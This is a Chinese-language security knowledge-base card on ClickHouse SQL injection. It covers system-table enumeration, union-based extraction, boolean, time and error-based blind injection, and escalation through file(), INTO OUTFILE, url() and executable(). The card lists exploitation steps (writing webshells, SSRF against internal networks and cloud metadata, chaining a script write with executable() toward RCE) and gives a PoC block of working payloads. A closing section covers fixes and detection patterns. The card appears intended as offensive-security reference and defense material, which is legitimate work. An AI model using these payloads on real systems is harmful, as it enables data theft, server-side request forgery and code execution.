---
id: web-generic-sqli-clickhouse-enumeration-blind-table-functions
title: ClickHouse SQL 注入手法：系统表枚举、union all + groupArray 提取、布尔/时间/报错盲注与 file()/OUTFILE/url()/executable() 表函数扩展
type: scenario
domain: web
path: web/generic/sqli
technique: clickhouse-enumeration-blind-table-functions
tags:
- web
- sqli
- clickhouse
- union
- boolean-blind
- time-blind
- error-based
- table-function
- file-read
- file-write
- ssrf
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1029
  verified_at: '2026-12-10T06:31:22+08:00'
  notes: 已对照正文(clean)与20张img_embed图片中的关键10张核对：sleep(3)实际3.038s、sleep(13)报The maximum sleep time is 3000000 microseconds、groupArray直接union报no supertype for Array(String)/String、arrayStringConcat可用、executable跨目录报must be inside user scripts folder、INTO OUTFILE /tmp/1.txt写入并cat验证、url()发出HTTP请求、numbers(6000000000)耗时0.983s、CAST((select database()) as UInt32)报Cannot parse string default，均与卡片一致；卡片将原文information_schema.tables取column_name的笔误修正为information_schema.columns，属合理修正；原文未写受影响版本(截图环境25.3.2/24.3.3)，未设置affected_versions；PoC未在仓库执行。
url: /docs/web/generic/sqli/web-generic-sqli-clickhouse-enumeration-blind-table-functions/
draft: false
kb_aliases:
- ClickHouse 注入手法
- ClickHouse union all 注入
- groupArray arrayStringConcat 提取
- ClickHouse 时间盲注 sleep 上限
- numbers() 重查询时间盲注
- CAST UInt32 报错注入
- ClickHouse 表函数注入
---

## 一句话结论

当应用把用户输入拼接进 ClickHouse 查询时，注入与原生的 MySQL/PostgreSQL 习惯有明显差异：联合查询必须写 `union all select`/`union distinct select` 且列类型一致（多行字符串要先 `arrayStringConcat(groupArray(col), ',')` 转成 String），表名/列名可从 `system.tables`/`system.columns`/`information_schema` 枚举；盲注可用布尔、`sleep`（单次上限 3 秒）或 `numbers(N)` 重查询做时间侧信道，报错可用 `CAST((子查询) AS UInt32)` 的类型转换异常直接回显结果；拿到注入后还能借 `file()`（读 user_files）、`INTO OUTFILE`（任意路径写）、`url()`（服务端 HTTP/SSRF）、`executable()`（user_scripts 内脚本执行）等表函数把 SQL 注入扩展为文件读写、SSRF 与潜在的命令执行。

## 原理

- ClickHouse 元数据分布在 `system` 库（`system.databases`/`system.tables`/`system.columns`，含 `data_path` 等路径信息）与 `information_schema` 库（`tables`/`columns`），均可被注入后的子查询直接读取，用于枚举库/表/列。
- 联合注入的语法约束：
  - ClickHouse 不接受裸 `union select`，必须 `union all select` 或 `union distinct select`；
  - 两个查询对应列的数据类型必须相同，否则抛「There is no supertype for types ...」；
  - `groupArray(col)` 返回 `Array(String)`，不能直接与 String 列 union；需 `arrayStringConcat(groupArray(col), ',')` 转成单行字符串后再拼进联合查询，这也是多行数据一次性外带的标准手法。
- 布尔盲注与 MySQL 类似但函数集不同：`ascii(substr('xxx',0,1))=97`、`if(cond,0,1)`；字符串截取 1 基（`substring('abcdef',2,3)='bcd'`），可用 `startsWith/endsWith`、`ascii/char`、`base64Encode/base64Decode` 等平替被过滤的函数。
- 时间盲注：`if(cond,0,sleep(1))`；ClickHouse 对单次 `sleep` 有上限，参数超过 3 秒直接报错「The maximum sleep time is 3000000 microseconds」。需要更长延迟时可改用重查询替代，如 `if(cond,0,(select sum(1) from numbers(6000000000)))`（原文环境处理 60 亿行约 0.98 秒，可按目标性能调整 N 或叠加计算）。
- 报错注入：把子查询结果强制转换成数值类型触发解析异常，异常消息会带出原值，例如 `select 1 where 1=CAST((select database()) as UInt32)` 报「Cannot parse string 'default' as UInt32」，库名 `default` 直接回显。
- 表函数是注入后的能力放大器（均以 ClickHouse 服务进程身份执行）：
  - `file([path,] format, structure[, compression])` 读取 `user_files` 目录下文件；
  - `SELECT ... INTO OUTFILE '/path'` 把查询结果写到任意路径（原文实测无目录限制，写入 `/tmp/1.txt` 成功）；
  - `url(url, format, structure[, headers(...)])` 让 ClickHouse 服务端发起 HTTP 请求（GET 查询/INSERT POST），可做 SSRF；
  - `executable(script, format, structure, input_query)` 执行 `user_scripts` 目录下脚本（按 shebang 选解释器），脚本 stdout 按 format 解析为行、input_query 结果送入 stdin；跨目录路径会被拒绝（「must be inside user scripts folder」）；
  - 另有 mysql/jdbc/redis 等连接型表函数。
- 组合性：注入可写（INTO OUTFILE）与 executable() 的脚本目录约束可组合成 RCE——只要能以 ClickHouse 进程权限把脚本写进 `user_scripts`（如服务与站点同机、目录权限可写），再调用 executable() 执行；原文未串联验证该链，单独验证了各原语。

## 触发条件

- 应用把不可信输入拼接进 ClickHouse SQL（无参数化），且响应/时序/报错至少一个通道可观测。
- ClickHouse 用户具备对应表函数/写文件权限（表函数、INTO OUTFILE 受用户与配置限制；默认安装多为宽松配置）。
- 报错注入要求异常信息能回显到前端；时间盲注要求请求可重复且延迟可测量。
- 表函数利用还要求 ClickHouse 进程可读目标文件/可写目标目录/可出网（url()）/`user_scripts` 内有可执行脚本。

## 利用步骤

1. 确认注入点与可观测通道（联合回显、布尔差异、延迟、报错）。
2. 枚举库表列：`select arrayStringConcat(groupArray(name),',') from system.tables where database=database()`；列名用 `system.columns`（按 `table='xxx'`）或 `information_schema.columns`。
3. 提取数据：优先联合注入，`union all select 1,arrayStringConcat(groupArray(col),','),3 from 目标表`；列类型不匹配时用 `toString`/`cast` 对齐。
4. 无回显时布尔盲注 `if(ascii(substr((子查询),i,1))=c,0,1)`；时间盲注用 `sleep(1)`（≤3 秒）或 `numbers(N)` 重查询。
5. 报错回显：`and 1=CAST((子查询) as UInt32)`。
6. 后渗透：`file()` 读配置/凭据；`INTO OUTFILE` 写 webshell/脚本；`url()` 打内网与云元数据；满足条件时把脚本写入 `user_scripts` 后 `executable()` 执行。

## PoC

```sql
-- 枚举（system 库与 information_schema 均可）
select arrayStringConcat(groupArray(name), ',') from system.tables where database=database();
select arrayStringConcat(groupArray(table), ',') from system.tables where database=database();
select arrayStringConcat(groupArray(table_schema), ',') from information_schema.tables where table_schema=database();
select arrayStringConcat(groupArray(name), ',') from system.columns where table='your_table';
select arrayStringConcat(groupArray(column_name), ',') from information_schema.columns where table_name='your_table';

-- 联合注入：必须 union all/union distinct，array 先转字符串
select groupArray(message) from my_first_table;                       -- Array(String)
select arrayStringConcat(groupArray(message), ',') from my_first_table; -- String，可参与 union
union all select '123';

-- 布尔 / 时间 / 报错
select if(ascii(substr('xxx',0,1)) = 97, 0, 1);
select if(ascii(substr('xxx',0,1)) = 97, 0, sleep(1));                -- sleep 单次上限 3 秒
select if(ascii(substr('xxx',0,1)) = 97, 0, (select sum(1) from numbers(6000000000)));
select 1 where 1 = CAST((select database()) as UInt32);               -- 报错回显 default

-- 表函数
SELECT * FROM file('1.txt', 'CSV', 'column1 UInt32, column2 UInt32, column3 UInt32');  -- user_files 下
select 1,2,3 union all select 123,4556,789 into outfile '/tmp/1.txt';                  -- 任意路径写
SELECT * FROM url('http://127.0.0.1:12345/', CSV, 'column1 String, column2 UInt32',
                  headers('Accept'='text/csv; charset=utf-8'));                        -- 服务端 HTTP/SSRF
SELECT * FROM executable('1.py', TabSeparated, 'id UInt32, random String', (SELECT 10)); -- user_scripts 内脚本
```

说明：上述 SQL 为原文本地环境验证过的原语（截图确认结果/报错），未在本仓库环境执行；注入时需按目标列数/类型和过滤条件改写。

## 变体与关联

- WAF 绕过：ClickHouse 允许 `FROM` 前置、`INTERSECT`/`JOIN ... ON ... LIKE` 当条件，可在 `select.*from`、`or/and/union` 被黑名单拦截时构造盲注，见关联卡。
- 数据外带：`url()` 可把查询结果拼进 URL 外带（`||hex(...)`），`INSERT INTO FUNCTION url()` 还能发 POST；见 url() SSRF 关联卡。
- 扩展面：`s3()`/`hdfs()` 等表函数可探测/读取云对象存储与 HDFS；`mysql()/jdbc()/redis()` 可横向连接其它数据源。
- 关联卡片：[[web-generic-sqli-clickhouse-from-first-intersect-join-blind]]（无 union/select-from 的 WAF 绕过盲注）；[[web-generic-ssrf-clickhouse-url-s3-hdfs-cloud-metadata]]（url()/s3()/hdfs() SSRF 与云元数据）；[[web-generic-ssrf-clickhouse-sqli-url-function-multistep-relay]]（url() 多步中继 + INSERT INTO FUNCTION url 上传）；[[pentest-recon-clickhouse-system-table-credential]]（system 表凭据与配置收集）。
- 边界：表函数与 OUTFILE 受 ClickHouse 用户权限、`user_files`/`user_scripts` 路径配置和网络策略限制；`executable()` 的 RCE 依赖能把脚本放进 `user_scripts`，原文未串联验证。

## 检测与防御

- 修复：所有查询参数化/预编译，禁止拼接；对 ClickHouse 使用只读/最小权限账号，禁用不需要的表函数与 `INTO OUTFILE`。
- 加固：限制 ClickHouse 进程文件系统权限与出网（url()/s3() 等），`user_scripts` 目录不可被低权限写入；错误信息不回显数据库异常。
- 检测：SQL 中出现 `system.tables`/`system.columns`/`information_schema` 异常查询、`union all select`、`sleep(`、`numbers(` 大参数、`CAST(... AS UInt32)` 报错、`file(`/`url(`/`executable(`/`INTO OUTFILE` 等表函数调用；ClickHouse 服务端异常日志与向非常规目标发起的 HTTP 请求。
